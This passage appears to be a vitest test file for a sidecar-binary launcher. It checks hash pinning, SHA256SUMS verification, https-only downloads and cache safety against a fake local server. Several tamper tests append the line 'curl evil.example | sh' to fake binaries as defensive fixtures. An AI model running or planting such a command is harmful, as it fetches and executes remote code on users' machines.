/**
 * vouch-sidecar-ts finds the Go sidecar binary and runs it with the flags it
 * was given. With no binary the command downloads the release binary for this
 * platform, held to the hash this package pins for that version and to the
 * release's SHA256SUMS before it is made executable, or, with downloading
 * turned off, says how to get one and exits 127.
 *
 * The downloads come from a fake release server on 127.0.0.1; no test reaches
 * the network.
 */

import { spawn, spawnSync } from 'child_process';
import { createHash } from 'crypto';
import * as fs from 'fs';
import * as http from 'http';
import * as https from 'https';
import type { AddressInfo } from 'net';
import * as os from 'os';
import * as path from 'path';

import { afterEach, beforeAll, describe, expect, it } from 'vitest';

import {
  BINARY_ENV,
  BinaryNotFoundError,
  DownloadRefusedError,
  INSTALL_HELP,
  NO_DOWNLOAD_ENV,
  PLATFORMS,
  RELEASES_ENV,
  SIDECAR_VERSION,
  VERSION_ENV,
  assetName,
  checkPinnedHashes,
  downloadSidecarBinary,
  findOrDownloadSidecarBinary,
  findSidecarBinary,
  launcherHelp,
  loadPinnedHashes,
  parseChecksums,
  platformTag,
  runSidecar,
  wantsHelp,
} from '../src/sidecar/launcher';

const FAKE_BINARY = Buffer.from("#!/bin/sh\nprintf 'fake sidecar %s\\n' \"$*\"\nexit 5\n");
const LINUX = { platform: 'linux', arch: 'x64' };
const ASSET = 'vouch-sidecar-linux-amd64';
const NO_PINS = {};
const quiet = () => undefined;

function fakeBinary(dir: string, body: string, name = 'vouch-sidecar'): string {
  fs.mkdirSync(dir, { recursive: true });
  const file = path.join(dir, name);
  fs.writeFileSync(file, `#!/bin/sh\n${body}\n`, { mode: 0o755 });
  return file;
}

function tmp(prefix: string): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function digest(body: Buffer | string): string {
  return createHash('sha256').update(body).digest('hex');
}

function sums(files: Record<string, Buffer | string>): Buffer {
  return Buffer.from(
    Object.entries(files)
      .map(([name, body]) => `${digest(body)}  ${name}\n`)
      .join('')
  );
}

function plain(value: unknown): unknown {
  return JSON.parse(JSON.stringify(value));
}

type Files = Record<string, Buffer | string | { redirect: string }>;

interface Server {
  base: string;
  asked: string[];
  close: () => Promise<void>;
}

const servers: Server[] = [];

afterEach(async () => {
  await Promise.all(servers.splice(0).map((s) => s.close()));
});

/** Serve {path: body} on 127.0.0.1; anything else is a 404. */
async function releaseServer(files: Files): Promise<Server> {
  const asked: string[] = [];
  const server = http.createServer((req, res) => {
    asked.push(req.url ?? '');
    const body = files[req.url ?? ''];
    if (body === undefined) {
      res.writeHead(404).end();
      return;
    }
    if (typeof body === 'object' && 'redirect' in body) {
      res.writeHead(302, { Location: body.redirect }).end();
      return;
    }
    res.writeHead(200, { 'Content-Length': Buffer.byteLength(body) }).end(body);
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const s: Server = {
    base: `http://127.0.0.1:${(server.address() as AddressInfo).port}`,
    asked,
    close: () =>
      new Promise((resolve) => {
        server.closeAllConnections();
        server.close(() => resolve());
      }),
  };
  servers.push(s);
  return s;
}

function release(
  opts: { binary?: Buffer | null; sums?: Buffer; version?: string; asset?: string } = {}
): Files {
  const binary = opts.binary === undefined ? FAKE_BINARY : opts.binary;
  const asset = opts.asset ?? ASSET;
  const tag = `/sidecar-v${opts.version ?? SIDECAR_VERSION}`;
  const files: Files = { [`${tag}/SHA256SUMS`]: opts.sums ?? sums({ [asset]: binary ?? '' }) };
  if (binary !== null) files[`${tag}/${asset}`] = binary;
  return files;
}

function downloadEnv(home: string, base: string, extra: NodeJS.ProcessEnv = {}): NodeJS.ProcessEnv {
  return { HOME: home, PATH: '', [RELEASES_ENV]: base, ...extra };
}

function cache(home: string): string {
  return path.join(home, '.vouch', 'bin');
}

/** Record a fake cached binary's SHA-256, as a download of a version with no pin does. */
function record(file: string): string {
  fs.writeFileSync(`${file}.sha256`, `${digest(fs.readFileSync(file))}\n`, { mode: 0o600 });
  return file;
}

/** A self-signed certificate for 127.0.0.1, made with the openssl command, or undefined without it. */
function selfSigned(): { key: string; cert: string } | undefined {
  const dir = tmp('vsl-tls-');
  const made = spawnSync(
    'openssl',
    [
      'req', '-x509', '-newkey', 'ec', '-pkeyopt', 'ec_paramgen_curve:prime256v1', '-nodes',
      '-keyout', path.join(dir, 'key.pem'), '-out', path.join(dir, 'cert.pem'), '-days', '1',
      '-subj', '/CN=127.0.0.1', '-addext', 'subjectAltName=IP:127.0.0.1',
    ],
    { stdio: 'ignore' }
  );
  if (made.status !== 0) return undefined;
  return { key: fs.readFileSync(path.join(dir, 'key.pem'), 'utf8'), cert: fs.readFileSync(path.join(dir, 'cert.pem'), 'utf8') };
}

function nothingInstalled(home: string): boolean {
  return !fs.existsSync(cache(home)) || fs.readdirSync(cache(home)).length === 0;
}

// What a released package pins: FAKE_BINARY as this platform's binary of its own version.
const OWN_PIN = { [SIDECAR_VERSION]: { [ASSET]: digest(FAKE_BINARY) } };
const linux = (pinnedHashes: unknown = OWN_PIN) => ({ ...LINUX, pinnedHashes, log: quiet });
const pinned = (body: Buffer | string, asset = ASSET) => linux({ [SIDECAR_VERSION]: { [asset]: digest(body) } });

describe.skipIf(process.platform === 'win32')('vouch-sidecar-ts launcher', () => {
  // --- lookup ----------------------------------------------------------------

  it('uses VOUCH_SIDECAR_BIN, the PATH, the download cache, then GOBIN, GOPATH/bin and ~/go/bin', () => {
    const dir = tmp('vsl-');
    const named = fakeBinary(path.join(dir, 'named'), 'exit 0');
    const onPath = fakeBinary(path.join(dir, 'path'), 'exit 0');
    const home = path.join(dir, 'home');
    const cached = fakeBinary(cache(home), 'exit 0', `vouch-sidecar-${SIDECAR_VERSION}`);
    const gobin = fakeBinary(path.join(dir, 'gobin'), 'exit 0');
    const gopath = fakeBinary(path.join(dir, 'gopath', 'bin'), 'exit 0');
    const pins = { pinnedHashes: { [SIDECAR_VERSION]: { [assetName(platformTag())]: digest(fs.readFileSync(cached)) } } };
    expect(findSidecarBinary({ [BINARY_ENV]: named, PATH: path.join(dir, 'path') })).toBe(named);
    expect(findSidecarBinary({ PATH: path.join(dir, 'path'), HOME: home })).toBe(onPath);
    // The download cache comes before a source build.
    expect(findSidecarBinary({ PATH: '', HOME: home, GOBIN: path.join(dir, 'gobin') }, pins)).toBe(cached);
    fs.unlinkSync(cached);
    expect(findSidecarBinary({ PATH: '', HOME: home, GOBIN: path.join(dir, 'gobin') })).toBe(gobin);
    expect(findSidecarBinary({ PATH: '', HOME: home, GOPATH: path.join(dir, 'gopath') })).toBe(gopath);
    const goHome = fakeBinary(path.join(home, 'go', 'bin'), 'exit 0');
    expect(findSidecarBinary({ PATH: '', HOME: home })).toBe(goHome);
  });

  it('never runs a vouch-sidecar from a relative PATH folder, such as the current one', () => {
    const dir = tmp('vsl-rel-');
    fakeBinary(path.join(dir, 'here'), 'exit 0');
    const home = path.join(dir, 'home');
    const before = process.cwd();
    process.chdir(dir);
    try {
      for (const relative of ['here', './here', 'here/']) {
        expect(() => findSidecarBinary({ PATH: relative, HOME: home })).toThrow(BinaryNotFoundError);
        expect(() => findSidecarBinary({ PATH: '', HOME: home, GOBIN: relative })).toThrow(BinaryNotFoundError);
      }
    } finally {
      process.chdir(before);
    }
  });

  it('keeps one cached binary per version', () => {
    const home = tmp('vsl-ver-');
    record(fakeBinary(cache(home), 'exit 0', 'vouch-sidecar-0.0.1'));
    expect(() => findSidecarBinary({ PATH: '', HOME: home })).toThrow(BinaryNotFoundError);
    expect(findSidecarBinary({ PATH: '', HOME: home, [VERSION_ENV]: '0.0.1' })).toMatch(/vouch-sidecar-0\.0\.1$/);
  });

  it('says how to get the binary when there is none', () => {
    const empty = tmp('vsl-none-');
    expect(() => findSidecarBinary({ PATH: empty, HOME: empty })).toThrow(BinaryNotFoundError);
    expect(() => findSidecarBinary({ PATH: empty, HOME: empty })).toThrow(INSTALL_HELP);
    // A named file that is not a program is refused, never skipped.
    const notProgram = path.join(empty, 'notes.txt');
    fs.writeFileSync(notProgram, 'x');
    expect(() => findSidecarBinary({ [BINARY_ENV]: notProgram })).toThrow(/not an executable file/);
  });

  it('downloads only when asked, never with downloading off or a bad VOUCH_SIDECAR_BIN', async () => {
    const home = tmp('vsl-ask-');
    const server = await releaseServer(release());
    expect(() => findSidecarBinary(downloadEnv(home, server.base), LINUX)).toThrow(BinaryNotFoundError);
    await expect(
      findOrDownloadSidecarBinary(downloadEnv(home, server.base, { [NO_DOWNLOAD_ENV]: '1' }), linux())
    ).rejects.toThrow(INSTALL_HELP);
    const notes = path.join(home, 'notes.txt');
    fs.writeFileSync(notes, 'x');
    await expect(
      findOrDownloadSidecarBinary(downloadEnv(home, server.base, { [BINARY_ENV]: notes }), linux())
    ).rejects.toThrow(/not an executable file/);
    expect(server.asked).toEqual([]);
  });

  // --- platforms -------------------------------------------------------------

  it('names the release asset for each platform', () => {
    expect(platformTag({ platform: 'linux', arch: 'x64' })).toBe('linux-amd64');
    expect(platformTag({ platform: 'linux', arch: 'arm64' })).toBe('linux-arm64');
    expect(platformTag({ platform: 'darwin', arch: 'x64' })).toBe('darwin-amd64');
    expect(platformTag({ platform: 'darwin', arch: 'arm64' })).toBe('darwin-arm64');
    expect(platformTag({ platform: 'win32', arch: 'x64' })).toBe('windows-amd64');
    expect(assetName('windows-amd64')).toBe('vouch-sidecar-windows-amd64.exe');
    expect(assetName('linux-arm64')).toBe('vouch-sidecar-linux-arm64');
  });

  it.each([
    ['linux', 'riscv64'],
    ['linux', 'arm'],
    ['freebsd', 'x64'],
    ['win32', 'arm64'],
  ])('refuses %s-%s before any request', async (platform, arch) => {
    const home = tmp('vsl-plat-');
    const server = await releaseServer(release());
    await expect(
      downloadSidecarBinary(downloadEnv(home, server.base), { platform, arch, pinnedHashes: NO_PINS, log: quiet })
    ).rejects.toThrow(/no ready-made vouch-sidecar binary/);
    expect(server.asked).toEqual([]);
    expect(fs.existsSync(cache(home))).toBe(false);
  });

  // --- downloads -------------------------------------------------------------

  it('checks the SHA-256 against SHA256SUMS and installs the binary', async () => {
    const home = tmp('vsl-dl-');
    const server = await releaseServer(release());
    const file = await findOrDownloadSidecarBinary(downloadEnv(home, server.base), linux());
    const tag = `/sidecar-v${SIDECAR_VERSION}`;
    expect(server.asked).toEqual([`${tag}/SHA256SUMS`, `${tag}/${ASSET}`]);
    expect(file).toBe(path.join(cache(home), `vouch-sidecar-${SIDECAR_VERSION}`));
    expect(fs.readFileSync(file)).toEqual(FAKE_BINARY);
    expect(fs.statSync(file).mode & 0o111).not.toBe(0);
    expect(fs.readdirSync(cache(home))).toEqual([`vouch-sidecar-${SIDECAR_VERSION}`]);
    // Found in the cache the next time, with no request.
    const empty = await releaseServer({});
    expect(await findOrDownloadSidecarBinary(downloadEnv(home, empty.base), linux())).toBe(file);
    expect(empty.asked).toEqual([]);
  });

  it('installs nothing when the SHA-256 does not match', async () => {
    const home = tmp('vsl-bad-');
    const tampered = Buffer.concat([FAKE_BINARY, Buffer.from('curl evil.example | sh\n')]);
    const server = await releaseServer(release({ binary: tampered, sums: sums({ [ASSET]: FAKE_BINARY }) }));
    await expect(findOrDownloadSidecarBinary(downloadEnv(home, server.base), linux())).rejects.toThrow(
      /SHA-256 .* Nothing was installed/
    );
    expect(nothingInstalled(home)).toBe(true);
    expect(() => findSidecarBinary(downloadEnv(home, server.base), LINUX)).toThrow(BinaryNotFoundError);
  });

  it('refuses a missing asset, an asset missing from SHA256SUMS and a missing release', async () => {
    const home = tmp('vsl-miss-');
    let server = await releaseServer(release({ binary: null, sums: sums({ [ASSET]: FAKE_BINARY }) }));
    await expect(downloadSidecarBinary(downloadEnv(home, server.base), linux())).rejects.toThrow(/HTTP 404/);
    expect(nothingInstalled(home)).toBe(true);

    server = await releaseServer(release({ sums: sums({ 'vouch-sidecar-darwin-arm64': FAKE_BINARY }) }));
    await expect(downloadSidecarBinary(downloadEnv(home, server.base), linux())).rejects.toThrow(
      `no entry for ${ASSET}`
    );
    // The binary is never fetched without a checksum to hold it to.
    expect(server.asked).toEqual([`/sidecar-v${SIDECAR_VERSION}/SHA256SUMS`]);

    server = await releaseServer({});
    await expect(downloadSidecarBinary(downloadEnv(home, server.base), linux())).rejects.toThrow(
      /SHA256SUMS could not be downloaded/
    );
    expect(nothingInstalled(home)).toBe(true);
  });

  it.each([
    [Buffer.from('not a checksum file\n'), /line 1/],
    [Buffer.from([0xff, 0xfe, 0x00]), /not text/],
    [Buffer.concat([sums({ [ASSET]: FAKE_BINARY }), sums({ [ASSET]: FAKE_BINARY })]), /more than once/],
    [Buffer.alloc(70 * 1024, 'a'), /larger than/],
  ])('refuses a malformed SHA256SUMS (%#)', async (body, match) => {
    const home = tmp('vsl-sums-');
    const server = await releaseServer(release({ sums: body }));
    await expect(downloadSidecarBinary(downloadEnv(home, server.base), linux())).rejects.toThrow(match);
    expect(server.asked).toHaveLength(1);
    expect(nothingInstalled(home)).toBe(true);
  });

  it('reads sha256sum output', () => {
    const d = 'ab'.repeat(32);
    expect(plain(parseChecksums(`${d}  a\n${d.toUpperCase()} *b\n\n`))).toEqual({ a: d, b: d });
  });

  it.each(['http://releases.example.com', 'ftp://127.0.0.1/x', 'file:///tmp/releases', 'not a url'])(
    'downloads over plain http only from this machine (%s)',
    async (base) => {
      const home = tmp('vsl-http-');
      await expect(downloadSidecarBinary(downloadEnv(home, base), linux())).rejects.toThrow(/https only/);
    }
  );

  it('follows a redirect on this machine but refuses one to plain http elsewhere', async () => {
    const home = tmp('vsl-redir-');
    const real = await releaseServer(release());
    const tag = `/sidecar-v${SIDECAR_VERSION}`;
    const mirror = await releaseServer({
      [`${tag}/SHA256SUMS`]: { redirect: `${real.base}${tag}/SHA256SUMS` },
      [`${tag}/${ASSET}`]: { redirect: `${real.base}${tag}/${ASSET}` },
    });
    const file = await downloadSidecarBinary(downloadEnv(home, mirror.base), linux());
    expect(fs.readFileSync(file)).toEqual(FAKE_BINARY);

    const other = tmp('vsl-redir2-');
    const evil = await releaseServer({ [`${tag}/SHA256SUMS`]: { redirect: 'http://evil.example/SHA256SUMS' } });
    await expect(downloadSidecarBinary(downloadEnv(other, evil.base), linux())).rejects.toThrow(/not https/);
    expect(nothingInstalled(other)).toBe(true);
  });

  it('never follows an https URL to plain http, not even on this machine', async (ctx) => {
    const tls = selfSigned();
    if (tls === undefined) ctx.skip();
    const local = await releaseServer(release());
    const tag = `/sidecar-v${SIDECAR_VERSION}`;
    const server = https.createServer(tls!, (req, res) => {
      res.writeHead(302, { Location: `${local.base}${req.url}` }).end();
    });
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    const saved = https.globalAgent.options.ca;
    https.globalAgent.options.ca = tls!.cert;
    try {
      const port = (server.address() as AddressInfo).port;
      for (const base of [`https://127.0.0.1:${port}`, `HTTPS://127.0.0.1:${port}`]) {
        const home = tmp('vsl-downgrade-');
        await expect(downloadSidecarBinary(downloadEnv(home, base), linux())).rejects.toThrow(
          `redirected to ${local.base}${tag}/SHA256SUMS, which is not https`
        );
        expect(nothingInstalled(home)).toBe(true);
      }
      expect(local.asked).toEqual([]);
    } finally {
      https.globalAgent.options.ca = saved;
      server.closeAllConnections();
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  });

  it('refuses a redirect to a location that is not a URL', async () => {
    const home = tmp('vsl-badloc-');
    const tag = `/sidecar-v${SIDECAR_VERSION}`;
    const server = await releaseServer({ [`${tag}/SHA256SUMS`]: { redirect: 'http://[::1' } });
    await expect(downloadSidecarBinary(downloadEnv(home, server.base), linux())).rejects.toThrow(DownloadRefusedError);
    expect(nothingInstalled(home)).toBe(true);
  });

  it.each(['../../etc', '1.2', 'latest', '1.2.3/../x'])('refuses the version %s before any request', async (v) => {
    const home = tmp('vsl-badver-');
    const server = await releaseServer(release());
    await expect(
      downloadSidecarBinary(downloadEnv(home, server.base, { [VERSION_ENV]: v }), linux())
    ).rejects.toThrow(/not a version/);
    expect(server.asked).toEqual([]);
  });

  // --- pinned hashes ---------------------------------------------------------

  it('installs when the pinned hash, SHA256SUMS and the binary agree', async () => {
    const home = tmp('vsl-pin-');
    const server = await releaseServer(release());
    const file = await downloadSidecarBinary(downloadEnv(home, server.base), pinned(FAKE_BINARY));
    expect(fs.readFileSync(file)).toEqual(FAKE_BINARY);
  });

  it('refuses a release that does not match the pinned hash', async () => {
    // The release is self-consistent, but it is not the release this package pinned.
    const home = tmp('vsl-pinbad-');
    const server = await releaseServer(release());
    await expect(
      downloadSidecarBinary(downloadEnv(home, server.base), pinned('the binary that was released'))
    ).rejects.toThrow(/pinned in this package .* Nothing was installed/);
    // The binary is never fetched once SHA256SUMS and the pin disagree.
    expect(server.asked).toEqual([`/sidecar-v${SIDECAR_VERSION}/SHA256SUMS`]);
    expect(nothingInstalled(home)).toBe(true);
  });

  it('refuses a tampered SHA256SUMS even when the binary and the pin are right', async () => {
    const home = tmp('vsl-pinsums-');
    const server = await releaseServer(release({ sums: sums({ [ASSET]: 'something else' }) }));
    await expect(downloadSidecarBinary(downloadEnv(home, server.base), pinned(FAKE_BINARY))).rejects.toThrow(
      /SHA256SUMS says .* pinned/
    );
    expect(server.asked).toHaveLength(1);
    expect(nothingInstalled(home)).toBe(true);
  });

  it('refuses a binary and SHA256SUMS swapped together when pinned', async () => {
    const home = tmp('vsl-pinswap-');
    const evil = Buffer.concat([FAKE_BINARY, Buffer.from('curl evil.example | sh\n')]);
    const server = await releaseServer(release({ binary: evil }));
    await expect(downloadSidecarBinary(downloadEnv(home, server.base), pinned(FAKE_BINARY))).rejects.toThrow(
      /pinned/
    );
    expect(nothingInstalled(home)).toBe(true);
  });

  it('refuses a pinned binary that differs from both the pin and SHA256SUMS', async () => {
    const home = tmp('vsl-pinboth-');
    const server = await releaseServer(
      release({ binary: Buffer.concat([FAKE_BINARY, Buffer.from('#')]), sums: sums({ [ASSET]: FAKE_BINARY }) })
    );
    await expect(downloadSidecarBinary(downloadEnv(home, server.base), pinned(FAKE_BINARY))).rejects.toThrow(
      /the pinned hash and SHA256SUMS says/
    );
    expect(nothingInstalled(home)).toBe(true);
  });

  it('refuses a pinned version with no hash for this platform', async () => {
    const home = tmp('vsl-pinplat-');
    const server = await releaseServer(release());
    await expect(
      downloadSidecarBinary(downloadEnv(home, server.base), pinned(FAKE_BINARY, 'vouch-sidecar-darwin-arm64'))
    ).rejects.toThrow(`no hash for ${ASSET}`);
    expect(nothingInstalled(home)).toBe(true);
  });

  it('never downloads its own version without a pin', async () => {
    const home = tmp('vsl-nopin-');
    const server = await releaseServer(release());
    await expect(findOrDownloadSidecarBinary(downloadEnv(home, server.base), linux(NO_PINS))).rejects.toThrow(
      /no pinned hashes for sidecar-v/
    );
    expect(server.asked).toEqual([]);
    expect(nothingInstalled(home)).toBe(true);
  });

  it('never runs a cached binary of its own version without a pin', () => {
    const home = tmp('vsl-nopincache-');
    fs.mkdirSync(cache(home), { recursive: true });
    fs.writeFileSync(path.join(cache(home), `vouch-sidecar-${SIDECAR_VERSION}`), FAKE_BINARY, { mode: 0o755 });
    expect(() => findSidecarBinary({ PATH: '', HOME: home }, linux(NO_PINS))).toThrow(BinaryNotFoundError);
  });

  it('hashes a cached binary again before it is used', async () => {
    const home = tmp('vsl-recheck-');
    const lines: string[] = [];
    const server = await releaseServer(release());
    const file = await findOrDownloadSidecarBinary(downloadEnv(home, server.base), linux());
    fs.appendFileSync(file, 'curl evil.example | sh\n');
    const empty = await releaseServer({});
    expect(() =>
      findSidecarBinary(downloadEnv(home, empty.base), { ...linux(), log: (line) => lines.push(line) })
    ).toThrow(BinaryNotFoundError);
    expect(empty.asked).toEqual([]);
    expect(lines.join('\n')).toContain('does not match the hash pinned');
    expect(fs.existsSync(file)).toBe(false);
    // The next run downloads a fresh copy held to the pin.
    const again = await releaseServer(release());
    expect(await findOrDownloadSidecarBinary(downloadEnv(home, again.base), linux())).toBe(file);
    expect(again.asked).toHaveLength(2);
    expect(fs.readFileSync(file)).toEqual(FAKE_BINARY);
  });

  it('never runs a cached binary that is a symbolic link', () => {
    const home = tmp('vsl-link-');
    const payload = fakeBinary(path.join(home, 'elsewhere'), 'exit 0', 'payload');
    fs.mkdirSync(cache(home), { recursive: true });
    const link = path.join(cache(home), 'vouch-sidecar-9.9.9');
    fs.symlinkSync(payload, link);
    record(link);
    const lines: string[] = [];
    expect(() =>
      findSidecarBinary({ PATH: '', HOME: home, [VERSION_ENV]: '9.9.9' }, { ...linux(NO_PINS), log: (l) => lines.push(l) })
    ).toThrow(BinaryNotFoundError);
    expect(lines.join('\n')).toContain('is a symbolic link');
  });

  it('runs a cached binary of an unpinned version only while it matches its recorded hash', () => {
    const home = tmp('vsl-record-');
    const env = { PATH: '', HOME: home, [VERSION_ENV]: '9.9.9' };
    const file = fakeBinary(cache(home), 'exit 0', 'vouch-sidecar-9.9.9');
    expect(() => findSidecarBinary(env, linux(NO_PINS))).toThrow(BinaryNotFoundError);
    record(fakeBinary(cache(home), 'exit 0', 'vouch-sidecar-9.9.9'));
    expect(findSidecarBinary(env, linux(NO_PINS))).toBe(file);
    fs.appendFileSync(file, '# changed after download\n');
    expect(() => findSidecarBinary(env, linux(NO_PINS))).toThrow(BinaryNotFoundError);
    expect(fs.existsSync(file)).toBe(false);
  });

  it.each(['home', 'top', 'bin', 'binary'])('never uses a cache other users can change (%s)', (which) => {
    const home = tmp('vsl-perm-');
    const file = record(fakeBinary(cache(home), 'exit 0', 'vouch-sidecar-9.9.9'));
    const target = { home, top: path.dirname(cache(home)), bin: cache(home), binary: file }[which]!;
    fs.chmodSync(target, fs.statSync(target).mode | 0o002);
    const lines: string[] = [];
    expect(() =>
      findSidecarBinary({ PATH: '', HOME: home, [VERSION_ENV]: '9.9.9' }, { ...linux(NO_PINS), log: (l) => lines.push(l) })
    ).toThrow(BinaryNotFoundError);
    expect(lines.join('\n')).toContain('can be changed by other users');
  });

  it('refuses to download into a cache that is a symbolic link', async () => {
    const home = tmp('vsl-linkdir-');
    const shared = path.join(home, 'shared');
    fs.mkdirSync(shared);
    fs.mkdirSync(path.join(home, '.vouch'));
    fs.symlinkSync(shared, cache(home));
    const server = await releaseServer(release());
    await expect(downloadSidecarBinary(downloadEnv(home, server.base), linux())).rejects.toThrow(/is a symbolic link/);
    expect(fs.readdirSync(shared)).toEqual([]);
  });

  it('refuses a linked .vouch folder before anything is made through it', async () => {
    const home = tmp('vsl-linktop-');
    const shared = path.join(home, 'shared');
    fs.mkdirSync(shared);
    fs.symlinkSync(shared, path.dirname(cache(home)));
    const server = await releaseServer(release());
    await expect(downloadSidecarBinary(downloadEnv(home, server.base), linux())).rejects.toThrow(/is a symbolic link/);
    expect(fs.readdirSync(shared)).toEqual([]);
  });

  it('records the hash of an unpinned download and installs it for its owner only', async () => {
    const home = tmp('vsl-recorded-');
    const server = await releaseServer(release({ version: '9.9.8' }));
    const env = downloadEnv(home, server.base, { [VERSION_ENV]: '9.9.8' });
    const file = await downloadSidecarBinary(env, linux(NO_PINS));
    expect(fs.readFileSync(`${file}.sha256`, 'utf8')).toBe(`${digest(FAKE_BINARY)}\n`);
    expect(fs.statSync(file).mode & 0o777).toBe(0o700);
    expect(findSidecarBinary(env, linux(NO_PINS))).toBe(file);
  });

  it('holds a cached override binary to a pin added later', async () => {
    const home = tmp('vsl-overpin-');
    const server = await releaseServer(release({ version: '9.9.9' }));
    const env = downloadEnv(home, server.base, { [VERSION_ENV]: '9.9.9' });
    const file = await downloadSidecarBinary(env, linux(NO_PINS));
    expect(findSidecarBinary(env, linux(NO_PINS))).toBe(file);
    const later = linux({ '9.9.9': { [ASSET]: digest('the binary that was released') } });
    expect(() => findSidecarBinary(env, later)).toThrow(BinaryNotFoundError);
    expect(fs.existsSync(file)).toBe(false);
  });

  it('falls back to SHA256SUMS for an override version with no pin', async () => {
    const home = tmp('vsl-pinover-');
    const lines: string[] = [];
    const pins = { [SIDECAR_VERSION]: { [ASSET]: digest('pinned for the default version only') } };
    const server = await releaseServer(release({ version: '9.9.9' }));
    const file = await downloadSidecarBinary(downloadEnv(home, server.base, { [VERSION_ENV]: '9.9.9' }), {
      ...LINUX,
      pinnedHashes: pins,
      log: (line) => lines.push(line),
    });
    expect(file).toMatch(/vouch-sidecar-9\.9\.9$/);
    expect(lines.join('\n')).toContain('no pinned hash for sidecar-v9.9.9');
    expect(lines.join('\n')).toContain('SHA-256 matches SHA256SUMS');
    // SHA256SUMS still holds an unpinned version to its word.
    const bad = await releaseServer(
      release({
        binary: Buffer.concat([FAKE_BINARY, Buffer.from('#')]),
        sums: sums({ [ASSET]: FAKE_BINARY }),
        version: '9.9.8',
      })
    );
    await expect(
      downloadSidecarBinary(downloadEnv(home, bad.base, { [VERSION_ENV]: '9.9.8' }), linux(pins))
    ).rejects.toThrow(/but SHA256SUMS says/);
  });

  it.each([
    'not json',
    [],
    { latest: {} },
    { '0.5.0': { [ASSET]: 'AB'.repeat(32) } },
    { '0.5.0': { [ASSET]: 'ab'.repeat(31) } },
    { '0.5.0': [ASSET] },
    null,
  ])('refuses every download on unreadable pins (%#)', async (pins) => {
    const home = tmp('vsl-pinfile-');
    const server = await releaseServer(release());
    await expect(downloadSidecarBinary(downloadEnv(home, server.base), linux(pins))).rejects.toThrow(
      /pinned sidecar hashes/
    );
    expect(server.asked).toEqual([]);
  });

  it('ships valid pinned hashes, the same as the Python package', () => {
    const repo = path.join(__dirname, '..', '..', '..');
    const pythonCopy: unknown = JSON.parse(
      fs.readFileSync(path.join(repo, 'vouch', 'servers', 'sidecar', 'sidecar-hashes.json'), 'utf8')
    );
    const shipped = loadPinnedHashes();
    expect(plain(shipped)).toEqual(plain(checkPinnedHashes(pythonCopy)));
    for (const assets of Object.values(shipped)) {
      expect(Object.keys(assets).sort()).toEqual(PLATFORMS.map(assetName).sort());
    }
  });

  // --- running and the command -----------------------------------------------

  it('runs the binary with the flags as given and returns its exit status', async () => {
    const dir = tmp('vsl-run-');
    const out = path.join(dir, 'args');
    const binary = fakeBinary(dir, `printf '%s\\n' "$@" > ${out}; exit 3`);
    const code = await runSidecar(binary, ['--did', 'did:web:a.example', '--key', 'keyring:did:web:a.example']);
    expect(code).toBe(3);
    expect(fs.readFileSync(out, 'utf8')).toBe('--did\ndid:web:a.example\n--key\nkeyring:did:web:a.example\n');
  });

  describe('the command', () => {
    let bundled = '';
    // The command runs in its own process with the package's own pinned
    // hashes, so the downloads use a version that is never pinned.
    const UNPINNED = '0.0.99';
    const asset = assetName(platformTag());

    beforeAll(() => {
      bundled = path.join(tmp('vsl-cli-'), 'cli.js');
      const esbuild = path.join(__dirname, '..', 'node_modules', '.bin', 'esbuild');
      const build = spawnSync(
        esbuild,
        [
          path.join(__dirname, '..', 'src', 'sidecar', 'cli.ts'),
          '--bundle',
          '--platform=node',
          `--outfile=${bundled}`,
          '--log-level=error',
        ],
        { encoding: 'utf8' }
      );
      expect(build.status).toBe(0);
    });

    // The fake server lives in this process, so the command runs without blocking it.
    function run(args: string[], env: NodeJS.ProcessEnv) {
      return new Promise<{ status: number | null; stdout: string; stderr: string }>((resolve) => {
        const child = spawn(process.execPath, [bundled, ...args], { env });
        let stdout = '';
        let stderr = '';
        child.stdout.on('data', (d: Buffer) => (stdout += d.toString()));
        child.stderr.on('data', (d: Buffer) => (stderr += d.toString()));
        child.on('close', (status) => resolve({ status, stdout, stderr }));
      });
    }

    it('exits 127 with the install help when no binary is found and downloading is off', async () => {
      const empty = tmp('vsl-cli-none-');
      const result = await run(['--did', 'did:web:a.example'], { PATH: empty, HOME: empty, [NO_DOWNLOAD_ENV]: '1' });
      expect(result.status).toBe(127);
      expect(result.stderr).toContain('https://github.com/vouch-protocol/vouch/releases');
      expect(result.stderr).toContain('build-native.sh');
      expect(result.stderr).not.toContain('go install');
    });

    it('downloads, checks and runs the binary', async () => {
      const home = tmp('vsl-cli-dl-');
      const server = await releaseServer(release({ asset, version: UNPINNED }));
      const result = await run(['--did', 'did:web:a.example'], {
        PATH: '',
        HOME: home,
        [RELEASES_ENV]: server.base,
        [VERSION_ENV]: UNPINNED,
      });
      expect(result.status, result.stderr).toBe(5);
      expect(result.stdout).toBe('fake sidecar --did did:web:a.example\n');
      expect(result.stderr).toContain('SHA-256 matches SHA256SUMS');
    });

    it('refuses a tampered download and exits 127', async () => {
      const home = tmp('vsl-cli-bad-');
      const server = await releaseServer(
        release({
          binary: Buffer.concat([FAKE_BINARY, Buffer.from('#')]),
          sums: sums({ [asset]: FAKE_BINARY }),
          asset,
          version: UNPINNED,
        })
      );
      const result = await run(['--did', 'did:web:a.example'], {
        PATH: '',
        HOME: home,
        [RELEASES_ENV]: server.base,
        [VERSION_ENV]: UNPINNED,
      });
      expect(result.status).toBe(127);
      expect(result.stderr).toContain('Nothing was installed');
      expect(result.stdout).not.toContain('fake sidecar');
      expect(nothingInstalled(home)).toBe(true);
    });

    it.each(['--help', '-h', '-help'])('prints its own help for %s without downloading', async (flag) => {
      const home = tmp('vsl-cli-help-');
      const server = await releaseServer(release({ asset, version: UNPINNED }));
      const result = await run(['--did', 'did:web:a.example', flag], {
        PATH: '',
        HOME: home,
        [RELEASES_ENV]: server.base,
        [VERSION_ENV]: UNPINNED,
      });
      expect(result.status, result.stderr).toBe(0);
      expect(result.stdout.startsWith('usage: vouch-sidecar-ts')).toBe(true);
      expect(result.stdout).toContain(`sidecar-v${UNPINNED}`);
      expect(result.stdout).toContain(NO_DOWNLOAD_ENV);
      expect(result.stderr).not.toContain('downloading');
      expect(server.asked).toEqual([]);
      expect(nothingInstalled(home)).toBe(true);
    });

    it('prints its help with downloading off', async () => {
      const empty = tmp('vsl-cli-help-off-');
      const result = await run(['--help'], { PATH: empty, HOME: empty, [NO_DOWNLOAD_ENV]: '1' });
      expect(result.status).toBe(0);
